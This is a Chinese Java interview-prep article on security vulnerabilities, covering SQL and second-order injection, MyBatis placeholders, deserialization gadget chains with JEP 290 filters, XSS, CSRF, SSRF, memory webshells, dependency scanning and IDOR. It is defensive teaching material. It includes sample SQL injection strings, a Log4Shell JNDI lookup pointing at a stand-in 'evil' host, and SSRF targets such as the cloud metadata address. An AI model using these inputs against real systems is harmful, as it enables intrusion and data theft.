# Java 面试深挖 38 · 安全漏洞攻防（注入 / 反序列化 / 依赖治理）

> 第 38 期。33 期讲的是「认证授权怎么设计」，本期讲的是「设计完了还有哪些口子会被打穿」。两条实测线贯穿全文：SQL 注入（拼接 / 预编译 / 二次注入，sqlite3 实测）与 Java 反序列化（流字节解剖 / readObject 钩子 / JEP 290 白名单拦截，JDK 21 实测）。所有利用链只讲结构不给可用载荷——面试答原理足够，答"怎么用"是自杀。

---

## L0 一切漏洞的同一个模型：信任边界

**漏洞的定义只有一句话**：不可信数据进入了可信执行路径。拆开是三个要素，缺一不可：

- **入口**：数据从哪进来（HTTP 参数、文件、消息体、反序列化流、依赖包）。
- **通道**：谁把它解析成语法（SQL 解析器、XML 解析器、EL 表达式引擎、JNDI）。
- **汇聚点**：最终谁拿着它干活（`execute`、`eval`、`Runtime.exec`、`Method.invoke`）。

防御的本质不是"过滤坏字符"，而是**让数据永远到不了语法层**。本期所有漏洞都按这三要素拆。

- **攻击面清单**：Java 后端高频 8 项，见下表。

| 攻击面 | 入口 | 通道 | 汇聚点 | 本期章节 |
|---|---|---|---|---|
| SQL 注入 | 请求参数 | SQL 解析器 | `Statement.execute` | L1-L3 |
| 反序列化 | 字节流 | `ObjectInputStream` | `readObject` → 链式调用 | L4-L6 |
| XSS | 存储 / 回显 | 浏览器 HTML/JS 解析 | `innerHTML` / `eval` | L7 |
| CSRF | 浏览器自动带凭据 | Cookie 机制 | 被信任的写接口 | L8 |
| SSRF | URL 参数 | HTTP 客户端 | 内网请求 | L8 |
| 内存马 | 一次漏洞利用 | Web 容器 | Filter / Servlet 注册 | L9 |
| 依赖漏洞 | 传递依赖 | 组件自身解析器 | 各异（JNDI / 反射） | L10 |
| 越权 | 对象 ID | 权限校验缺失 | 数据读写接口 | L11 |

**- 数形结合**：这张表的每一行都是"入口 × 通道 × 汇聚点"三元组。面试被问"你们怎么做安全"时，按三要素答比背清单高一个档次——因为三要素解释了**为什么**某个防御有效，而不是**有**某个防御。

---

## L1 SQL 注入：拼接与参数绑定（实测）

- **先看实测**：sqlite3 内存库，脚本 `exp38/sql_injection.py`，三组数据如下。

| 写法 | 输入 | 返回行数 | 结论 |
|---|---|---|---|
| 字符串拼接 | `alice' OR '1'='1` | **3** | 注入成立，全表拖出 |
| 预编译参数绑定 | 同上 | **0** | 参数当纯文本，注入失效 |
| 二次注入（拼接爆发） | 存入 `nobody' OR balance > 0--` | **4 行被改写** | 存储安全 ≠ 使用安全 |

**原理：语法层与数据层的分离。** 拼接写法把用户输入直接写进 SQL 文本，解析器分不清 `'alice'` 是数据还是语法的一部分——单引号闭合后 `OR` 就成了语法。参数绑定（`PreparedStatement`）的流程完全不同：

```java
// 漏洞写法：数据进语法层
String sql = "SELECT * FROM users WHERE name = '" + name + "'";
stmt.executeQuery(sql);

// 安全写法：数据走独立通道
PreparedStatement ps = conn.prepareStatement(
    "SELECT * FROM users WHERE name = ?");
ps.setString(1, name);   // 参数只进数据通道，永不参与解析
ps.executeQuery();
```

**- 原理解析**：JDBC 驱动对 `?` 占位符的处理是**协议级**的——MySQL 协议里 COM_STMT_EXECUTE 把参数以二进制编码单独发送，服务端解析 SQL 模板后再绑定参数。数据从未以文本形式出现在 SQL 语法流里，所以无论输入是什么，语法树已经定型。实测的 `EXPLAIN QUERY PLAN` 两组一致（都是 `SCAN users`）也印证：**参数绑定不改变执行计划，只改变数据的进入方式**。

**- 三个常见追问**：

- **预编译能防所有注入吗**：不能。表名、列名、`ORDER BY` 字段不能参数化（它们是语法不是数据），必须白名单。
- **转义（`replace(''', '''')`）行不行**：不行。宽字节注入（GBK 下 `%bf%27` 绕过）、不同数据库的转义规则差异都会绕过。参数绑定是唯一正解。
- **存储过程防注入吗**：只要内部还有动态拼接就照样注入，它是容器不是免疫。

---

## L2 二次注入：安全存进去，危险取出来

实测的第 3 组数据专门讲这个：**用预编译把 `nobody' OR balance > 0--` 安全存进表**（参数绑定，存的是纯文本）；**后续某段代码把它取出来拼进 UPDATE**：

```sql
UPDATE users SET balance = 999 WHERE name = 'nobody' OR balance > 0--'
```

`--` 注释掉尾部引号，`OR balance > 0` 改写了 WHERE 语义——实测 4 行全被改成 999。**数据在库里躺着的几年里一直是"数据"，直到某次被拼进 SQL 才变成"代码"。**

- **数形结合**：三跳时间轴，每一跳的"身份"都不同。

- **T0 存储**：参数绑定 → 数据层 → 安全。
- **T1 取出**：`SELECT name FROM users` → 得到带引号的字符串 → 还是数据。
- **T2 拼接**：字符串进 SQL 文本 → 语法层 → 爆发。

防御只有一条：**取出后使用时仍然走参数绑定**。ORM 让人产生的"框架已经帮我防了"的错觉，是二次注入最常见的温床——`createNativeQuery`、`@Query(nativeQuery=true)`、MyBatis 的 `${}` 都是拼接。

---

## L3 MyBatis 的边界：#{} 与 ${}

MyBatis 两个占位符的差别就是 L1 的两个世界：

| 写法 | 生成方式 | 底层 | 安全性 |
|---|---|---|---|
| `#{name}` | `?` 占位符 + 参数绑定 | `PreparedStatement` | 安全 |
| `${name}` | 字符串直接替换进 SQL | `Statement` 拼接 | 注入 |

```xml
<!-- 安全：参数绑定 -->
<select id="find" resultType="User">
    SELECT * FROM users WHERE name = #{name}
</select>

<!-- 危险：字符串替换，name 可以是 任意SQL -->
<select id="find" resultType="User">
    SELECT * FROM users WHERE name = '${name}'
</select>
```

**`${}` 只有三个合法场景**，且每一个都必须先白名单：

- `ORDER BY ${sortField}`：字段名是语法不能参数化。正确做法是 `if (allowed.contains(sortField))` 校验后再拼。
- 动态表名 / 分片后缀：同样白名单（如 `orders_${year}`，year 只允许 `2024|2025`）。
- `IN` 子句：**不要用 `${}`**，用 `<foreach>` 生成多个 `#{}` 占位符。

**- 四档回答对照**：

- **不及格**："MyBatis 有 # 和 $，用 # 就行。"
- **及格**："`#{}` 是参数绑定，`${}` 是字符串替换，`${}` 有注入风险。"
- **良好**：能说出 `${}` 的合法场景（ORDER BY / 表名）与对应白名单做法，能说出二次注入。
- **优秀**：能给出"三要素"框架——`${}` 的问题在于数据进了语法层；并主动提 nativeQuery、存储过程同样是拼接入口，安全边界是"参数化"而不是"用了哪个框架"。

---

## L4 反序列化：字节流里的钩子（实测）

`ObjectInputStream.readObject()` 不只是"把字节还原成对象"——它在还原过程中**自动回调类里的钩子方法**，这就是反序列化漏洞的总闸门。

**实测 1：一个 2 字段的普通类，序列化后 75 字节**（JDK 21，`exp38/SerDemo.java`）：

```
ac ed 00 05 73 72 00 07 53 65 72 44 65 6d 6f 00
00 00 00 00 00 00 01 02 00 02 49 00 05 76 61 6c
```

- **数形结合**：75 字节的流结构解剖如下表。

| 字节 | 含义 |
|---|---|
| `ac ed` | STREAM_MAGIC，Java 序列化流的固定开头 |
| `00 05` | STREAM_VERSION，协议版本 |
| `73` | TC_OBJECT 标记：后面跟一个对象 |
| `72` | TC_CLASSDESC 标记：后面跟类描述符 |
| `00 07` | 类名长度 7 |
| `53 65 72 44 65 6d 6f` | ASCII 的 `SerDemo` |
| `00...00 01` | serialVersionUID = 1 |
| `02` | 标志位（SC_SERIALIZABLE） |
| `00 02` | 字段个数 2 |
| `49 00 05 76 61 6c` | `I`（int）字段，名长度 5，`value` |

**实测 2：反序列化时 readObject 被自动调用**——打印出 `[钩子] readObject 被调用! name=demo value=42`。攻击者的全部算盘就打在这：**只要你反序列化的类图里有任何一个钩子链能走到危险方法，RCE 就成立**。

**实测 3：HashMap.readObject 内部调用 putVal → hash() → key.hashCode()**。这意味着反序列化一个 HashMap 就会**调任意 key 对象的 hashCode/equals**——这就是"链式调用"的起点：`readObject` → `hashCode` → `compare` → `transform` → … → `Runtime.exec`。链上每一环都是合法方法，没有一行是攻击者"注入"的代码，全部来自受害者 classpath 里已有的类。

- **四类钩子入口**：面试高频，如下。

- `readObject` / `readResolve`：自定义类的还原回调。
- `hashCode` / `equals` / `compareTo`：HashMap、TreeMap、PriorityQueue 还原时被调用。
- `toString` / `finalize`：日志、GC 时机触发。
- `Proxy.invoke`：动态代理还原时进入 InvocationHandler。

---

## L5 gadget chain：为什么"还原对象"能执行代码

利用链 = **入口钩子 + 传递链 + 危险汇聚点**，全部由 classpath 里现成的类拼成：

- **入口**：`ObjectInputStream.readObject`（或 fastjson 的 `JSON.parseObject` 带 autoType、log4j2 的 lookup）。
- **传递链**：Collections/BeanUtils/TemplateImpl 等库里的合法方法互相调用（典型如 CommonsCollections 的 Transformer 数组链、`TemplatesImpl.getOutputProperties` 进字节码加载）。
- **汇聚点**：`Runtime.exec` / `ProcessBuilder.start` / JNDI 远程类加载 / 字节码 defineClass。

- **三类入口的差别**：面试区分度所在，如下表。

| 入口 | 触发条件 | 历史事故 |
|---|---|---|
| 原生反序列化 | 任意 `readObject` 消费不可信流 | 大量中间件 CVE |
| fastjson autoType | `@type` 指定任意类 + autoType 开启 | 1.2.x 系列反复绕过 |
| log4j2 JNDI lookup | 日志内容含 `${jndi:ldap://...}` | Log4Shell（CVE-2021-44228） |

**log4j2 的链路值得单独画出来**：日志框架为了支持 `${ctx:xxx}` 这种查找语法，把"日志内容"交给 lookup 解析器——数据又进了语法层（本期第 4 次撞见同一个模型）。`${jndi:ldap://evil/Exp}` 让它去 LDAP 拿一个 Reference，再按 Reference 指示加载远程类。**修复史即防御层次**：2.15.0 禁 lookup → 2.16.0 移除 → 2.17.0 默认关闭 message lookup，JDK 8u191+ 也限制了 `trustURLCodebase` 默认关闭——两头都堵。

**- 红线提示**：本文不给任何可用载荷。面试讲清"链式调用的起点是 hashCode/equals、终点是 exec、中间全是合法方法"即达到优秀档；主动写利用链反而暴露风险意识不足。

---

## L6 反序列化防御：白名单是唯一解（实测）

**实测 4：JEP 290 的 `ObjectInputFilter`**（JDK 9+，JDK 17 起配合 JEP 415 上下文过滤器）：

```java
ois.setObjectInputFilter(info -> {
    if (info.serialClass() != null
            && !info.serialClass().getName().equals("SerDemo")
            && !info.serialClass().getName().startsWith("java.")) {
        return ObjectInputFilter.Status.REJECTED;   // 非白名单直接拒
    }
    return ObjectInputFilter.Status.ALLOWED;
});
```

实测输出：`SerDemo` 放行、`java.util.Date` 被拒——`filter status: REJECTED`。**过滤发生在类加载之前**，链子第一环都挂不上，后面自然无从谈起。

- **防御四层**：按可靠性排序如下。

1. **根本不反序列化**：换 JSON/Protobuf（无钩子机制）。能换就换，这是唯一的根治。
2. **白名单过滤**：`ObjectInputFilter` / JEP 290，只允许业务需要的类。注意黑名单必死——历史上的 `--add-opens`、`resolveClass` 黑名单被绕过无数次，因为 gadget 可以换（新库、新类、新链）。
3. **签名 / 加密流**：只有持有密钥方能构造合法流，防篡改。
4. **隔离**：反序列化放在无外网、低权限的进程里，即使 RCE 也炸不出去。

**fastjson / Jackson 同理**：fastjson 的 safeMode（1.2.68+）直接关掉 autoType；Jackson 的 `defaultTyping` 默认关闭，开它等于把 `@type` 递给攻击者。**"@type / defaultTyping / autoType 这类多态反序列化开关"是审查代码时的必查项**。

---

## L7 XSS：输出编码是唯一解

XSS 的本质是数据进了浏览器的语法层——HTML 解析、JS 解析或 URL 解析都算。三类：

- **反射型**：恶意内容在 URL 参数里，随响应回显，一次性。
- **存储型**：恶意内容入库，每个访问者都中招——危害最大的一类。
- **DOM 型**：后端根本没参与，前端 JS 用 `innerHTML` / `eval` 把脏数据当代码跑。

防御与 SQL 注入同构：**编码让数据永远不成语法**。关键在于编码函数必须匹配输出位置：

| 输出位置 | 编码方式 | 错误示范 |
|---|---|---|
| HTML 元素之间 | HTML 实体编码（`& < > " '`） | 只转 `<` 不转 `'` |
| HTML 属性 | 属性编码 + 引号包裹 | `value=${x}` 不加引号 |
| JS 字符串内 | JS 编码（`\x` / `\u`） | 用 HTML 编码代替 |
| URL 参数 | URL 编码 | 直接拼 `href=${x}` |
| JSON 响应 | JSON 编码（注意 `</script>`） | `text/html` 返回 JSON |

**- CSP 是第二道闸**：`Content-Security-Policy: script-src 'self'` 让内联脚本与外源脚本失效，即使编码有漏网之鱼也执行不起来。**过滤黑名单关键字（`script`、`onerror`）是伪防御**——大小写、事件属性、`javascript:` 伪协议的变体无穷多，和反序列化黑名单是同一个必死结构。

---

## L8 CSRF 与 SSRF：浏览器与服务端各自的"被信任"

**CSRF**：浏览器对同源 Cookie 的"自动携带"是信任来源。攻击者页面诱导你的浏览器向银行发转账请求——浏览器自动带上你的登录态，服务端看到合法 Cookie 就放行。

**- 三条防线**：

1. **CSRF Token**：服务端下发随机 token，写操作必须携带——跨站页面拿不到（同源策略保护）。
2. **SameSite Cookie**（`SameSite=Lax/Strict`）：浏览器层面拒绝跨站携带 Cookie，现代浏览器默认 Lax。
3. **关键操作二次确认 / 验证码**：兜底。

**SSRF**：服务端替你发请求，攻击者把内网地址塞进 URL 参数（`?url=http://169.254.169.254/...` 云元数据、`http://127.0.0.1:6379` 内网 Redis）。防御是**协议与目标双重白名单**：只允许 `http/https`、只允许解析后的 IP 在业务网段内（注意 DNS rebinding——先解析再校验，或者校验时把解析结果钉住）。

- **数形结合**：CSRF 与越权的对比——CSRF 是"身份是真的、意愿是假的"，越权是"意愿是真的、身份不够"。两者防御完全不同：前者查来源（Token/SameSite），后者查权限（每个接口对当前主体鉴权）。

---

## L9 内存马：无文件的持久化

一次成功的漏洞利用之后——不管是反序列化还是文件上传——攻击者可以不留任何文件，直接往 Web 容器注册一个 Filter/Servlet/Listener，之后所有请求都过它的手。这类"无文件后门"叫内存马，即内存 Webshell。

- **三个注入点**：Tomcat 为例，如下表。

| 注入点 | 注册方式 | 特征 |
|---|---|---|
| Filter | 向 `StandardContext.filterStart` 注册 | 请求必经，最常见 |
| Servlet | 注册到 `mapper` | 只对特定路径生效 |
| Listener | 加进 `ApplicationContext` | 触发时机随事件 |

- **检测思路**：面试可答的三板斧，如下。

1. **内存 diff**：`jmap` / heapdump 对比正常实例的 Filter/Servlet/Listener 列表，多出来的就是嫌疑。
2. **流量特征**：内存马常带固定请求头 / 参数当密钥，抓包看异常 header。
3. **字节码来源**：`Class.getProtectionDomain().getCodeSource()` 为空或指向临时目录的类，基本可以定性。

**- 原理解析**：内存马本质是"滥用容器自身的扩展机制"——Filter 本来就是给开发者的合法扩展点。所以它的存在性无法用"非法 API"识别，只能靠**与基线对比**（正常实例有哪些注册项）和**行为约束**（容器进程禁止动态注册、启动后只读）。

---

## L10 依赖漏洞与 SCA 治理

现代应用 80% 以上的代码在依赖里。**Log4Shell 的教训不是 log4j2 写错了 lookup，而是"每个传递依赖都携带自己的攻击面"**。

- **数形结合**：依赖爆炸半径的账，如下。

- 直接依赖 20 个，每个平均再带 5 个传递依赖 → 有效依赖面约 **100 个组件**。
- 组件的解析能力（XML / EL / JNDI / 反序列化）都是潜在通道。
- 一次 Log4Shell 类漏洞的修复量 = 每条依赖路径都要升级到安全版本（A→B→log4j 与 C→log4j 是两条路）。

- **SCA 三步**：Software Composition Analysis 的标准动作如下。

1. **资产清点**：`mvn dependency:tree` / SBOM（CycloneDX / SPDX）列出全部传递依赖与版本。
2. **漏洞比对**：对 NVD / OSV 数据库，标出 CVE 与影响版本区间（注意 fix 版本不一定是"最新"，经常是"最老的安全分支"）。
3. **修复优先级**：按 可利用性（有无 PoC/在野利用）× 触发条件（默认配置 vs 需开启）× 爆炸半径（核心链路 vs 边缘工具）排序。

**- 三个常见坑**：

- **只扫直接依赖**：漏掉传递依赖是绝大多数"我们没用 log4j"式翻车的原因。
- **升级不看兼容**：log4j 2.16→2.17 在某些版本组合下改变行为，灰度验证比一键全升重要。
- **修完不回归**：缓存里的旧包（私服、镜像层）会让修复无效，部署清单要连镜像层一起核对。

---

## L11 越权与 IDOR

33 期讲了认证，即你是谁；本期补权限，即你能动谁的。**越权 = 认证通过但授权缺失**，分两种：

- **水平越权**：用户 A 改个 `id` 就能读/写用户 B 的数据（IDOR，Insecure Direct Object Reference）。
- **垂直越权**：普通用户调管理员接口。

- **防御是每个接口四问**：与 33 期的网关边界接缝，如下。

1. **这个对象属于谁**？从会话/Token 取主体，不信任请求参数里的 `userId`。
2. **当前主体有权动它吗**？资源级鉴权（不是只判"已登录"）。
3. **校验和操作原子吗**？先查权限再查数据两步之间的 TOCTOU 也要防。
4. **网关鉴权够不够**？网关只能做粗粒度（登录/角色），资源归属必须在服务层。

**- 数形结合**：5000 万用户的系统里，随机猜一个 id 命中他人数据的概率 ≈ 100%——IDOR 不是"小概率撞上"，是"必然事件"。安全界的经验数字：外部 SRC 报告里 IDOR 长期占前三。

---

## L12 安全编码七坑（速查）

| # | 坑 | 后果 | 一行正解 |
|---|---|---|---|
| 1 | SQL 字符串拼接 | 注入 | `PreparedStatement` + `?` |
| 2 | `${}` 拼 ORDER BY | 注入 | 白名单字段 |
| 3 | 反序列化不可信流 | RCE | 不反序列化 / JEP 290 白名单 |
| 4 | autoType / defaultTyping 开启 | RCE | 关掉，用显式类型 |
| 5 | 输出不编码 | XSS | 按输出位置选编码 |
| 6 | 写操作无 CSRF Token | CSRF | Token + SameSite |
| 7 | 参数当身份用 | 越权 | 主体从会话取 + 资源级鉴权 |

- **加密四小坑**：附赠。硬编码密钥、ECB 模式同明文同密文、`Random` 代替 `SecureRandom` 种子可预测、MD5/SHA-1 存密码要换 bcrypt 或 Argon2。

---

## L13 数字速查

| 数字 | 含义 |
|---|---|
| 3 / 0 / 4 | 拼接泄露 3 行 / 预编译 0 行 / 二次注入改写 4 行（实测） |
| 75 字节 | 2 字段普通类的序列化流长度（实测） |
| `ac ed 00 05` | 序列化流魔数 + 版本（实测） |
| 2.0-beta9 ~ 2.14.1 | Log4Shell 影响版本区间 |
| 2.15 / 2.16 / 2.17 | log4j2 三步修复（禁 lookup → 移除 → 默认关） |
| 1.2.25 / 1.2.68 | fastjson 关 autoType 默认值 / safeMode |
| JDK 9 / 17 | JEP 290 过滤器 / JEP 415 上下文过滤器 |
| 8u191 | JDK 8 默认关闭 `trustURLCodebase` |
| ~100 | 20 直接依赖 × 5 传递的典型有效依赖面 |
| 前三 | IDOR 在外部 SRC 漏洞报告中的长期排名 |

---

## L14 十四条问答

**Q1：PreparedStatement 为什么能防注入？**
- 它把 SQL 模板与数据分两条通道发送（协议级参数绑定），数据永不参与语法解析，语法树在绑定前已定型。

**Q2：预编译能防 ORDER BY 注入吗？**
- 不能。`ORDER BY ?` 会被当作常量排序（优化器直接消掉）。字段名是语法不是数据，必须白名单。

**Q3：二次注入是什么？**
- 数据被安全存储（参数绑定），后续被取出拼进 SQL 时爆发。存储安全不等于使用安全，取出后仍须参数化。

**Q4：反序列化为什么能 RCE？**
- `readObject` 等钩子在还原时被自动回调，HashMap 又会调 key 的 `hashCode/equals`，链式调用最终可达 `Runtime.exec`，所有环节都是 classpath 中已有的合法方法。

**Q5：黑名单过滤反序列化类为什么不可靠？**
- gadget 可替换（新库、新类、新链），黑名单永远滞后于新发现；白名单只放行业务必需类，是结构性防御。

**Q6：JEP 290 解决了什么？**
- 在类加载前按序列化过滤器（类/数组深度/引用数）拒绝非法类，实测非白名单类直接 `REJECTED`。JDK 17 的 JEP 415 支持按上下文（哪个流）配置不同过滤器。

**Q7：log4j2 的 JNDI 注入根因？**
- 日志框架把日志内容交给 lookup 解析器，`${jndi:...}` 触发远程查找与类加载——数据进了语法层。修复是层层剥离 lookup 能力 + JDK 限制远程 codebase。

**Q8：fastjson 的 autoType 为什么危险？**
- `@type` 让攻击者指定任意类反序列化，等于把利用链入口递过去。safeMode 直接关闭该能力。

**Q9：XSS 过滤关键字为什么没用？**
- 与黑名单同构：大小写、事件属性、伪协议、编码变形无穷多。必须按输出位置做上下文编码 + CSP。

**Q10：CSRF 与越权的区别？**
- CSRF：身份真、意愿假，防来源（Token/SameSite）；越权：意愿真、身份不够，防权限（资源级鉴权）。

**Q11：SSRF 怎么防？**
- 协议白名单（仅 http/https）+ 解析后 IP 网段校验（防 DNS rebinding），敏感网段（云元数据、内网）硬拦截。

**Q12：内存马怎么查？**
- heapdump 对比注册项、流量特征、`getCodeSource()` 校验类来源。本质是与基线比对，不是找非法 API。

**Q13：SCA 为什么必须扫传递依赖？**
- 有效攻击面 ≈ 直接 × 传递（实测口径 20×5≈100），Log4Shell 式翻车都源于"只看直接依赖"。

**Q14：安全编码的第一原则？**
- **让数据永远不进语法层**。SQL 参数绑定、XSS 上下文编码、反序列化白名单、CSRF Token——全都是这一个原则的具体化。

---

## L15 三道模拟面试题（四档对照）

### 模拟题 1：给你一段 `SELECT * FROM user WHERE name = '${name}'` 的 MyBatis 代码，说说风险和改法。

- **不及格**：说"有风险"，但说不出 `${}` 与 `#{}` 的区别。
- **及格**：`${}` 是字符串替换会注入，改成 `#{}` 走参数绑定。
- **良好**：补二次注入——存进库的恶意数据取出后拼接同样会爆发；改法是读路径也参数化。
- **优秀**：按三要素答（入口=请求参数、通道=SQL 解析器、汇聚点=execute），指出 `${}` 的合法场景（ORDER BY/表名）必须白名单，并反问"项目里 nativeQuery 和存储过程也要一起审"。

### 模拟题 2：线上发现一个接口会反序列化用户上传的字节流，你怎么评估风险并加固？

- **不及格**：只说"升级 JDK"。
- **及格**：危险方法 readObject 链可致 RCE，应加白名单过滤。
- **良好**：分层答——短期 JEP 290/`ObjectInputFilter` 白名单 + 流量侧拦可疑流（魔数 `ac ed`）；中期改 JSON/Protobuf；长期把反序列化进程隔离（无外网低权限）。
- **优秀**：先问数据流全貌（谁写这个流、谁读、classpath 有什么），评估可利用性；指出黑名单不可靠、fastjson autoType 同类问题；给出可观测方案（过滤器命中打点）与灰度节奏。

### 模拟题 3：公司被扫出 Log4Shell 类依赖漏洞，你作为负责人怎么组织修复？

- **不及格**："把 log4j 升级到 2.17 就完了。"
- **及格**：扫全部依赖树找 log4j 版本，升级到安全版本。
- **良好**：SCA 三步（SBOM 清点 → CVE 比对 → 按爆炸半径排序），注意传递依赖多路径升级、私服缓存清掉、灰度验证。
- **优秀**：加临时缓解（`log4j2.formatMsgNoLookups=true` / WAF 拦 JNDI 特征）争取修复窗口；按 可利用性 × 触发条件 × 爆炸半径 排优先级；镜像层一起核对；修完回归 + 建立 SCA 常态化（每次构建扫）。

---

## L16 38 期地图（安全与前序接缝）

| 板块 | 期号 | 一句话抓手 |
|---|---|---|
| 注入防御 | 38 | 数据不进语法层（实测 3/0/4 行） |
| ORM 边界 | 38 + 24 | `#{}` vs `${}`，24 期讲 MyBatis 执行链 |
| 反序列化 | 38 | 钩子起点 hashCode，终点 exec，白名单是唯一解 |
| 认证授权 | 33 | 你是谁 / 你能动谁，本期 L11 接缝 |
| 依赖治理 | 38 | 传递依赖爆炸半径，SCA 三步 |
| 可观测接缝 | 28 | 过滤器命中打点、审计日志属于可观测 |
| 排查接缝 | 09 | 被打穿后的取证与止血 |

**- 下期建议主题**：第 39 期 Java 性能优化方法论（压测模型 → 瓶颈定位 → 优化四板斧：算法 / 并发 / IO / 缓存 → 优化的度量与回退），与 12 期（JVM 调优）、30 期（容量）衔接成完整性能线。
